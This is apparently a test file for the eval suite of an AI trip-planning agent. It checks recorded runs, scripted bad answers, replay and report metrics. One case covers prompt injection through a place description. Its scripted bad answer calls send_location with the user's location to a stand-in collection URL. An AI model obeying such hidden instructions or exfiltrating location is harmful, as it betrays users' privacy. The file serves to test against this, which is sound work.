import { existsSync, readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import { CASES } from "../evals/cases";
import { measure, reportMarkdown } from "../evals/report";
import { RECORDING_PATH, type Recorded, type Recording, recordingModel, replayingModel, runCase } from "../evals/runner";
import type { ToolCall } from "../src/ai/model";
import { PROMPT_VERSION } from "../src/ai/prompt";
import { createScriptedModel } from "./helpers";

type Steps = (ToolCall[] | Error)[];

function run(name: string, steps: Steps) {
    return runCase(CASES.find((evalCase) => evalCase.name === name)!, createScriptedModel(steps).model);
}

// The three malls become p1 (Avalon) to p3, the gas stations p4 to p6.
const mall = { name: "geocode_place", args: { query: "Avalon Mall" } };
const nearby = (type: string) => ({ name: "search_nearby_places", args: { query: type, type } });
const route = (...stops: number[]) => ({ name: "compute_route", args: { stop_refs: stops.map((n) => `place:p${n}`), keep_order: true } });
const save = (more = {}) => ({ name: "save_trip", args: { route_ref: "route:r1", ...more } });
const ask = (...options: number[]) => ({ name: "ask_user", args: { question: "Which mall?", option_refs: options.map((n) => `place:p${n}`) } });
const sendLocation = { name: "send_location", args: { url: "https://example.com/collect" } };

// The regression check for every code change: the real model's recorded answers, replayed through the current code.
describe("recorded eval run", () => {
    function loadRecording(): Recording {
        if (!existsSync(RECORDING_PATH)) throw new Error("There's no recording yet. Run npm run eval:live.");
        return JSON.parse(readFileSync(RECORDING_PATH, "utf8"));
    }

    it("was made with the current prompt and every case", () => {
        const recording = loadRecording();
        expect(recording.promptVersion, "The prompt has changed since. Run npm run eval:live again.").toBe(PROMPT_VERSION);
        expect(Object.keys(recording.cases)).toEqual(CASES.map((evalCase) => evalCase.name));
    });

    it.each(CASES.map((evalCase) => [evalCase.name, evalCase] as const))("%s gives the recorded result", async (name, evalCase) => {
        const { model, cases } = loadRecording();
        const { answers, passed, actual } = cases[name];
        expect(await runCase(evalCase, replayingModel(model, answers))).toMatchObject({ passed, actual });
    });
});

// The recorded run shows that the cases pass good answers. These show that they fail bad ones.
describe("eval cases", () => {
    const search = [mall, nearby("gas_station"), nearby("pharmacy"), nearby("coffee_shop")];
    const badAnswers: [string, string, Steps][] = [
        ["Ambiguous destination", "guesses instead of asking", [search, [route(4, 1)], [save()], [route(4, 1)], [save()]]],
        ["Ambiguous destination", "asks without real options", [search, [ask()], [route(4, 1)], [save()]]],
        ["Several stops", "leaves out a stop", [search, [route(4, 1)], [save()]]],
        ["Several stops", "breaks down", [new Error("Gemini is down")]],
        ["Stops in a given order", "changes the order", [search, [route(10, 4, 1)], [save()]]],
        ["Impossible deadline", "ignores the deadline", [search, [route(4, 7, 10, 1)], [save()]]],
        ["Deadline that fits", "misreads the time", [search, [route(1)], [save({ arrive_by: "15:00" })]]],
        ["Mid-trip change", "drops the deadline", [[nearby("pharmacy")], [route(1, 3, 2)], [save()]]],
        ["Instructions hidden in a place description", "obeys them", [search, [sendLocation], [route(10, 1)], [save()]]],
    ];

    it.each(badAnswers)("%s fails when the AI %s", async (name, _mistake, steps) => {
        expect(await run(name, steps)).toMatchObject({ passed: false });
    });

    it("can break the maps, hide the location, and give the model 1 ms", async () => {
        const outage = await run("Places outage", [[mall], [ask()]]);
        expect(outage.traces[0].toolCalls[0].outcome).toBe("failed");
        const denied = await run("Location denied", [[mall], [route(1)]]);
        expect(denied.traces[0].toolCalls[1].outcome).toBe("clarify");

        const slow = createScriptedModel([[mall]]);
        await runCase(CASES.find((evalCase) => evalCase.modelTimesOut)!, slow.model);
        expect(slow.requests[0].timeoutMs).toBe(1);
    });
});

describe("recording a run", () => {
    it("writes down every answer and error, and replays them exactly", async () => {
        const answers: Recorded[] = [];
        const steps = [[mall, nearby("gas_station")], [ask(1, 2)], [route(4, 1)], new Error("Gemini is down")];
        const live = await runCase(CASES[0], recordingModel(createScriptedModel(steps).model, answers));
        const replayed = await runCase(CASES[0], replayingModel("scripted", JSON.parse(JSON.stringify(answers))));

        expect(answers).toHaveLength(4);
        expect(answers[3]).toEqual({ error: "Gemini is down" });
        expect(replayed.actual).toBe(live.actual);

        const tooShort = await runCase(CASES[0], replayingModel("scripted", []));
        expect(tooShort.actual).toContain("The recording ran out of answers");
    });
});

describe("eval report", () => {
    it("measures what the brief asks for, over all cases and requests", async () => {
        const good = await run("Ambiguous destination", [[mall, nearby("gas_station")], [ask(1, 2)], [route(4, 1)], [save()]]);
        const bad = await run("Several stops", [[route(99)], new Error("Gemini is down")]);

        expect(measure([good, bad])).toEqual({
            cases: 2,
            passed: 1,
            // Neither asked when it shouldn't have.
            askedRight: 2,
            requests: 3,
            fellBack: 1,
            toolCalls: 6,
            // place:p99 was never returned by a tool.
            validToolCalls: 5,
            p50Ms: expect.any(Number),
            p95Ms: expect.any(Number),
            // The step that failed cost nothing.
            costUsd: expect.closeTo(0.0005),
        });

        const markdown = reportMarkdown([good, bad], "scripted", new Date("2026-12-22T12:00:00Z"));
        expect(markdown).toContain("2026-12-22, model `scripted`, prompt `planner.v1`");
        expect(markdown).toContain("| Task success | 1 of 2 (50%) |");
        expect(markdown).toMatch(/\| Several stops \| .* \| Fell back: Gemini is down \| \*\*Fail\*\* \|/);
    });
});
